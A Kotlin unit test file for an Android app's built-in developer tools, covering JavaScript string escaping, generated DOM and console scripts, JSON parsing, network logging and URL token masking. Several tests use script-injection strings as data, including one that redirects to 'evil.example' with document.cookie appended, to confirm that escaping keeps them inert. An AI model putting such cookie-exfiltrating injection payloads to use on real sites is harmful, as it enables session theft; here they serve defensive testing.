package com.anlix.shell.ui.devtools

import org.junit.Assert.assertEquals
import org.junit.Assert.assertFalse
import org.junit.Assert.assertNull
import org.junit.Assert.assertTrue
import org.junit.Test

class DevToolsJsTest {

    // ---------------------------------------------------------------
    // jsString escaping: user/page values must never break out of the
    // string literal they are embedded in.
    // ---------------------------------------------------------------

    @Test
    fun jsStringEscapesQuotesAndBackslashes() {
        assertEquals("\"plain\"", DevToolsJs.jsString("plain"))
        assertEquals("\"a\\\"b\"", DevToolsJs.jsString("a\"b"))
        assertEquals("\"a\\\\b\"", DevToolsJs.jsString("a\\b"))
        // Classic injection attempt stays inside the literal.
        val evil = "\"); steal(document.cookie); //"
        val literal = DevToolsJs.jsString(evil)
        assertEquals("\"\\\"); steal(document.cookie); //\"", literal)
        // And it round-trips back to the exact original value.
        assertEquals(evil, MiniJson.parseOrNull(literal))
    }

    @Test
    fun jsStringEscapesControlAndLineSeparators() {
        assertEquals("\"a\\nb\\tc\\rd\"", DevToolsJs.jsString("a\nb\tc\rd"))
        assertEquals("\"\\u0001\\u001f\\u007f\"", DevToolsJs.jsString("\u0001\u001F\u007F"))
        assertEquals("\"\\u2028\\u2029\"", DevToolsJs.jsString("\u2028\u2029"))
        // Angle brackets are escaped so the literal is inert inside HTML.
        assertEquals(
            "\"\\u003C/script\\u003E\"",
            DevToolsJs.jsString("</script>")
        )
        val original = "line1\nline2 \"quoted\" \\ </script> \u2028 end"
        assertEquals(original, MiniJson.parseOrNull(DevToolsJs.jsString(original)))
    }

    @Test
    fun generatedScriptsEmbedValuesOnlyAsEscapedLiterals() {
        val evilValue = "\"); window.location='https://evil.example/?c='+document.cookie; //"
        val script = DevToolsJs.setAttributeScript(7, "title", evilValue)
        assertTrue(script.contains(DevToolsJs.jsString(evilValue)))
        assertFalse(script.contains("setAttribute(\"title\", \"\");"))
        assertTrue(script.contains("dt.liveById(7)"))

        val consoleScript = DevToolsJs.consoleEvalScript(evilValue, selectedElementId = 3)
        assertTrue(consoleScript.contains("var code = " + DevToolsJs.jsString(evilValue)))
        assertTrue(consoleScript.contains("dt.liveById(3)"))

        val styleScript = DevToolsJs.setStyleScript(2, "color", "red; } </style><script>")
        assertTrue(styleScript.contains(DevToolsJs.jsString("red; } </style><script>")))
        assertFalse(styleScript.contains("</style>"))
    }

    @Test
    fun consoleScriptWithoutSelectionDoesNotBindDollarZero() {
        val script = DevToolsJs.consoleEvalScript("1+1", selectedElementId = null)
        assertFalse(script.contains("var selected = dt.liveById"))
        assertTrue(script.contains("(0, eval)(code)"))
    }

    // ---------------------------------------------------------------
    // evaluateJavascript result decoding + payload parsing
    // ---------------------------------------------------------------

    @Test
    fun decodeEvaluateResultUnwrapsJsonString() {
        assertEquals(
            "{\"ok\":true}",
            DevToolsJs.decodeEvaluateResult("\"{\\\"ok\\\":true}\"")
        )
        assertNull(DevToolsJs.decodeEvaluateResult("null"))
        assertNull(DevToolsJs.decodeEvaluateResult("undefined"))
        assertNull(DevToolsJs.decodeEvaluateResult(null))
        assertNull(DevToolsJs.decodeEvaluateResult(""))
        assertNull(DevToolsJs.decodeEvaluateResult("not json"))
        // A bare object is not one of our payloads.
        assertNull(DevToolsJs.decodeEvaluateResult("{\"ok\":true}"))
    }

    @Test
    fun parsePayloadReadsOkAndError() {
        val ok = DevToolsJs.parsePayload("\"{\\\"ok\\\":true,\\\"n\\\":5}\"")
        assertTrue(DevToolsJs.isOk(ok))
        assertEquals(5, (ok?.get("n") as Number).toInt())

        val failed = DevToolsJs.parsePayload(
            "\"{\\\"ok\\\":false,\\\"error\\\":\\\"boom\\\"}\""
        )
        assertFalse(DevToolsJs.isOk(failed))
        assertEquals("boom", DevToolsJs.errorOf(failed))
        assertTrue(DevToolsJs.errorOf(null).isNotBlank())
    }

    @Test
    fun miniJsonRoundTripsNestedData() {
        val value = mapOf<String, Any?>(
            "name" to "a\"b\\c\nd",
            "count" to 42.0,
            "ratio" to 1.5,
            "flag" to true,
            "nothing" to null,
            "list" to listOf(1.0, "two", false, listOf(mapOf("x" to "y")))
        )
        val parsed = MiniJson.parseOrNull(MiniJson.stringify(value))
        assertEquals(value, parsed)
    }

    @Test
    fun miniJsonRejectsGarbage() {
        assertNull(MiniJson.parseOrNull("{"))
        assertNull(MiniJson.parseOrNull("[1,]"))
        assertNull(MiniJson.parseOrNull("{\"a\":}"))
        assertNull(MiniJson.parseOrNull("\"unterminated"))
        assertNull(MiniJson.parseOrNull("true false"))
        assertEquals("A", MiniJson.parseOrNull("\"\\u0041\""))
        assertEquals(-12.5, MiniJson.parseOrNull("-12.5"))
    }

    // ---------------------------------------------------------------
    // Tree models
    // ---------------------------------------------------------------

    private fun node(
        id: Int,
        parent: Int,
        depth: Int,
        tag: String,
        children: Int = 0
    ) = DomNode(id, parent, depth, tag, "", "", "", children, hidden = false)

    private val sampleTree = listOf(
        node(1, 0, 0, "html", 1),
        node(2, 1, 1, "body", 2),
        node(3, 2, 2, "div", 1),
        node(4, 3, 3, "span"),
        node(5, 2, 2, "p")
    )

    @Test
    fun visibleTreeRowsHideCollapsedSubtrees() {
        assertEquals(sampleTree, DevToolsJs.visibleTreeRows(sampleTree, emptySet()))
        assertEquals(
            listOf(1, 2, 3, 5),
            DevToolsJs.visibleTreeRows(sampleTree, setOf(3)).map { it.id }
        )
        assertEquals(
            listOf(1, 2),
            DevToolsJs.visibleTreeRows(sampleTree, setOf(2)).map { it.id }
        )
        // Collapsing a leaf changes nothing.
        assertEquals(
            sampleTree,
            DevToolsJs.visibleTreeRows(sampleTree, setOf(4, 5))
        )
    }

    @Test
    fun breadcrumbWalksAncestorsRootFirst() {
        assertEquals(
            listOf("html", "body", "div", "span"),
            DevToolsJs.breadcrumb(sampleTree, 4).map { it.tag }
        )
        assertEquals(listOf("html"), DevToolsJs.breadcrumb(sampleTree, 1).map { it.tag })
        assertEquals(emptyList<DomNode>(), DevToolsJs.breadcrumb(sampleTree, 999))
    }

    @Test
    fun parseTreeAndDetailFromPayloads() {
        val treePayload = mapOf<String, Any?>(
            "ok" to true,
            "nodes" to listOf(
                mapOf<String, Any?>(
                    "id" to 1.0, "parent" to 0.0, "depth" to 0.0, "tag" to "html",
                    "idAttr" to "", "className" to "", "text" to "",
                    "childCount" to 1.0, "hidden" to false
                ),
                mapOf<String, Any?>(
                    "id" to 2.0, "parent" to 1.0, "depth" to 1.0, "tag" to "div",
                    "idAttr" to "main", "className" to "wrap big", "text" to "Hello",
                    "childCount" to 0.0, "hidden" to true
                ),
                mapOf<String, Any?>("id" to 0.0, "tag" to "") // dropped
            )
        )
        val nodes = DevToolsJs.parseTree(treePayload)
        assertEquals(2, nodes.size)
        assertEquals("main", nodes[1].idAttr)
        assertTrue(nodes[1].hidden)
        assertEquals(
            "<div id=\"main\" class=\"wrap big\"> Hello",
            DevToolsJs.nodeLabel(nodes[1])
        )

        val detail = DevToolsJs.parseDetail(
            mapOf<String, Any?>(
                "ok" to true, "id" to 2.0, "tag" to "div", "idAttr" to "main",
                "className" to "wrap big", "outerHtml" to "<div id=\"main\">Hello</div>",
                "outerHtmlTruncated" to false, "text" to "Hello",
                "attributes" to listOf(
                    mapOf("name" to "id", "value" to "main")
                ),
                "inlineStyle" to listOf(
                    mapOf("name" to "color", "value" to "red", "priority" to "important")
                ),
                "computedStyle" to listOf(
                    mapOf("name" to "display", "value" to "block", "priority" to "")
                ),
                "selector" to "div#main",
                "rect" to mapOf(
                    "x" to 1.0, "y" to 2.0, "width" to 100.0, "height" to 40.0
                ),
                "childCount" to 0.0, "hidden" to false
            )
        )
        assertEquals("div#main.wrap.big", DevToolsJs.detailTitle(detail!!))
        assertEquals("red", detail.inlineStyle[0].value)
        assertEquals("important", detail.inlineStyle[0].priority)
        assertNull(DevToolsJs.parseDetail(mapOf("ok" to false)))
    }

    // ---------------------------------------------------------------
    // Network merge + masking + formatting
    // ---------------------------------------------------------------

    @Test
    fun maskSensitiveUrlHidesTokensButKeepsShape() {
        assertEquals(
            "http://127.0.0.1:8888/lab?token=•••",
            DevToolsJs.maskSensitiveUrl("http://127.0.0.1:8888/lab?token=abc123")
        )
        assertEquals(
            "https://example.com/a?x=1&api_key=•••&y=2#frag",
            DevToolsJs.maskSensitiveUrl("https://example.com/a?x=1&api_key=sekret&y=2#frag")
        )
        assertEquals(
            "https://user:•••@example.com/",
            DevToolsJs.maskSensitiveUrl("https://user:hunter2@example.com/")
        )
        assertEquals(
            "https://example.com/plain?x=1",
            DevToolsJs.maskSensitiveUrl("https://example.com/plain?x=1")
        )
        assertEquals(
            "https://example.com/no-query",
            DevToolsJs.maskSensitiveUrl("https://example.com/no-query")
        )
    }

    @Test
    fun mergeNetworkEnrichesInterceptedWithPerformanceFacts() {
        val intercepted = listOf(
            InterceptedRequest("https://a.example/", "GET", true, 100),
            InterceptedRequest("https://a.example/app.js", "GET", false, 110),
            InterceptedRequest("https://a.example/api", "POST", false, 120),
            InterceptedRequest("https://a.example/app.js", "GET", false, 130)
        )
        val performance = listOf(
            PerformanceEntry(
                "https://a.example/app.js", "script", 50, 10, 2048, 2000, 5000, 200, "h2"
            ),
            PerformanceEntry(
                "https://a.example/api", "fetch", 80, 20, 512, 500, 900, 201, "h2"
            ),
            PerformanceEntry(
                "https://a.example/cached.css", "link", 5, 5, 0, 0, 300, 200, ""
            )
        )
        val rows = DevToolsJs.mergeNetwork(intercepted, performance)
        // 4 intercepted + 1 performance-only leftover; the second app.js
        // request has no performance entry left to consume.
        assertEquals(5, rows.size)
        assertEquals("document", rows[0].type)
        assertNull(rows[0].status)
        assertEquals(200, rows[1].status)
        assertEquals(2048L, rows[1].sizeBytes)
        assertEquals("POST", rows[2].method)
        assertEquals(201, rows[2].status)
        assertNull(rows[3].status)
        assertEquals("https://a.example/cached.css", rows[4].url)
        assertEquals(300L, rows[4].sizeBytes)
    }

    @Test
    fun mergeNetworkKeepsNativeErrorStatus() {
        val intercepted = listOf(
            InterceptedRequest(
                "https://a.example/missing", "GET", false, 100,
                status = 404, error = null
            )
        )
        val rows = DevToolsJs.mergeNetwork(intercepted, emptyList())
        assertEquals(404, rows[0].status)
    }

    @Test
    fun formatBytesAndDuration() {
        assertEquals("—", DevToolsJs.formatBytes(0))
        assertEquals("512 B", DevToolsJs.formatBytes(512))
        assertEquals("1.5 KB", DevToolsJs.formatBytes(1536))
        assertEquals("2.00 MB", DevToolsJs.formatBytes(2L * 1024 * 1024))
        assertEquals("—", DevToolsJs.formatDurationMs(0))
        assertEquals("250 ms", DevToolsJs.formatDurationMs(250))
        assertEquals("1.50 s", DevToolsJs.formatDurationMs(1500))
        assertEquals(
            "app.js",
            DevToolsJs.urlFileName("https://a.example/js/app.js?v=2#x")
        )
        assertEquals(
            "https://a.example",
            DevToolsJs.urlFileName("https://a.example/")
        )
    }

    // ---------------------------------------------------------------
    // Validation + snippets
    // ---------------------------------------------------------------

    @Test
    fun attributeAndStyleAndCookieNameValidation() {
        assertTrue(DevToolsJs.isValidAttributeName("class"))
        assertTrue(DevToolsJs.isValidAttributeName("data-value"))
        assertTrue(DevToolsJs.isValidAttributeName("aria-label"))
        assertFalse(DevToolsJs.isValidAttributeName(""))
        assertFalse(DevToolsJs.isValidAttributeName("on click"))
        assertFalse(DevToolsJs.isValidAttributeName("a=b"))
        assertFalse(DevToolsJs.isValidAttributeName("x\"y"))

        assertTrue(DevToolsJs.isValidStyleProperty("color"))
        assertTrue(DevToolsJs.isValidStyleProperty("font-size"))
        assertTrue(DevToolsJs.isValidStyleProperty("--accent-color"))
        assertTrue(DevToolsJs.isValidStyleProperty("-webkit-transform"))
        assertFalse(DevToolsJs.isValidStyleProperty(""))
        assertFalse(DevToolsJs.isValidStyleProperty("font size"))
        assertFalse(DevToolsJs.isValidStyleProperty("color:red"))
        assertFalse(DevToolsJs.isValidStyleProperty("--"))

        assertTrue(DevToolsJs.isValidCookieName("session_id"))
        assertFalse(DevToolsJs.isValidCookieName("a b"))
        assertFalse(DevToolsJs.isValidCookieName("a=b"))
        assertFalse(DevToolsJs.isValidCookieName("a;b"))
        assertFalse(DevToolsJs.isValidCookieName(""))
    }

    @Test
    fun snippetsRoundTripThroughStorageFormat() {
        val snippets = listOf(
            Snippet("1", "Highlight links", "document.querySelectorAll('a')", 1000L),
            Snippet("2", "Quotes \"and\" \\ slashes", "console.log(\"hi\\n\")", 2000L)
        )
        val restored = DevToolsJs.parseSnippets(DevToolsJs.serializeSnippets(snippets))
        assertEquals(snippets, restored)
        assertEquals(emptyList<Snippet>(), DevToolsJs.parseSnippets(null))
        assertEquals(emptyList<Snippet>(), DevToolsJs.parseSnippets("garbage"))
        assertEquals(emptyList<Snippet>(), DevToolsJs.parseSnippets("[{\"name\":\"\"}]"))
    }

    @Test
    fun storageScriptsUseOnlyTheRequestedArea() {
        val local = DevToolsJs.storageSetScript(
            DevToolsJs.StorageArea.LOCAL, "k", "v"
        )
        assertTrue(local.contains("window.localStorage.setItem"))
        assertFalse(local.contains("sessionStorage.setItem"))
        val session = DevToolsJs.storageRemoveScript(
            DevToolsJs.StorageArea.SESSION, "k"
        )
        assertTrue(session.contains("window.sessionStorage.removeItem"))
    }
}
